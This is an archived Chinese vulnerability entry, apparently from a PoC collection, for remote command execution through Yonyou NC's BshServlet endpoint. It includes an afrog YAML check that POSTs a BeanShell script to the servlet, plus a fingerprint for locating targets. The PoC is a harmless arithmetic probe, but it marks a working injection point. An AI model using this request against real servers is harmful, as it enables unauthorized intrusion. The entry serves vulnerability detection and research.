---
title: 'yonyou-nc-bsh-servlet-bshservlet-rce: 用友 NC bsh.servlet.BshServlet 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友NC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nc-bsh-servlet-bshservlet-rce.yaml
biupoc_url: https://poc.biu.life/ti/Lr4xuRnP3Bg1kayyuHCr28WeqfXC9gA7Yps1SejizmoVJ0G6XRa-rjl9DlffMoHF3KXaCQmR3NsARh6JLAeKOtmHqQVnIv0EMWP_qNq4NtTKGAL0LN4iV7O9gMPB-ul6XEBj8nbYuQ
references:
- https://blog.csdn.net/huangyongkang666/article/details/128612035
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-NC-bsh.servlet.BshServlet-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://jdr2021.github.io/2022/06/14/%E7%94%A8%E5%8F%8B-NC-bsh-servlet-BshServlet-RCE-%E5%88%A9%E7%94%A8%E6%96%B9%E6%B3%95/
- https://www.cnblogs.com/pursue-security/p/17685141.html
- https://github.com/H4K6/Goby-POC/blob/main/Yonyou_UFIDA_NC_bsh.servlet.BshServlet_rce.json
- https://cloud.tencent.com/developer/article/1843891
- https://cn-sec.com/archives/2149018.html
- https://zgao.top/%E7%94%A8%E5%8F%8B%E5%A4%9A%E4%B8%AA%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E5%90%88%E9%9B%86/
- https://avd.aliyun.com/detail?id=AVD-2022-1158606
- https://www.ddpoc.com/DVB-2021-2498.html
- https://nvd.nist.gov/vuln/detail/CVE-2025-34039
- https://cn-sec.com/archives/1750675.html
- https://www.cnblogs.com/rab3it/p/14843978.html
---

# yonyou-nc-bsh-servlet-bshservlet-rce: 用友 NC bsh.servlet.BshServlet 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Lr4xuRnP3Bg1kayyuHCr28WeqfXC9gA7Yps1SejizmoVJ0G6XRa-rjl9DlffMoHF3KXaCQmR3NsARh6JLAeKOtmHqQVnIv0EMWP_qNq4NtTKGAL0LN4iV7O9gMPB-ul6XEBj8nbYuQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友NC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 NC bsh.servlet.BshServlet 存在远程命令执行漏洞，通过BeanShell 执行远程命令获取服务器权限 icon_hash="1085941792"

## PoC

```yaml
id: yonyou-nc-bsh-servlet-bshservlet-rce

info:
    name: 用友 NC bsh.servlet.BshServlet 远程命令执行漏洞
    author: B1anda0
    severity: critical
    verified: true
    description: 用友 NC bsh.servlet.BshServlet 存在远程命令执行漏洞，通过BeanShell 执行远程命令获取服务器权限 icon_hash="1085941792"
    reference:
        - https://mp.weixin.qq.com/s/FvqC1I_G14AEQNztU0zn8A
    tags: yonyou,yonyounc,rce
    created: 2023/06/26

set:
    r1: randomInt(8000, 9999)
    r2: randomInt(8000, 9999)
rules:
    r0:
        request:
            method: POST
            path: /servlet/~ic/bsh.servlet.BshServlet
            body: bsh.script=print%28{{r1}}*{{r2}}%29%3B
        expression: response.status == 200 && response.body.bcontains(bytes(string(r1 * r2)))
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-nc-bsh-servlet-bshservlet-rce-用友-nc-bsh-servlet-bshservlet-远程命令执行漏洞.yaml`](../../pocs/2025/2025_yonyou-nc-bsh-servlet-bshservlet-rce-用友-nc-bsh-servlet-bshservlet-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nc-bsh-servlet-bshservlet-rce.yaml
- https://blog.csdn.net/huangyongkang666/article/details/128612035
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-NC-bsh.servlet.BshServlet-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://jdr2021.github.io/2022/06/14/%E7%94%A8%E5%8F%8B-NC-bsh-servlet-BshServlet-RCE-%E5%88%A9%E7%94%A8%E6%96%B9%E6%B3%95/
- https://www.cnblogs.com/pursue-security/p/17685141.html
- https://github.com/H4K6/Goby-POC/blob/main/Yonyou_UFIDA_NC_bsh.servlet.BshServlet_rce.json
- https://cloud.tencent.com/developer/article/1843891
- https://cn-sec.com/archives/2149018.html
- https://zgao.top/%E7%94%A8%E5%8F%8B%E5%A4%9A%E4%B8%AA%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E5%90%88%E9%9B%86/
- https://avd.aliyun.com/detail?id=AVD-2022-1158606
- https://www.ddpoc.com/DVB-2021-2498.html
- https://nvd.nist.gov/vuln/detail/CVE-2025-34039
- https://cn-sec.com/archives/1750675.html
- https://www.cnblogs.com/rab3it/p/14843978.html
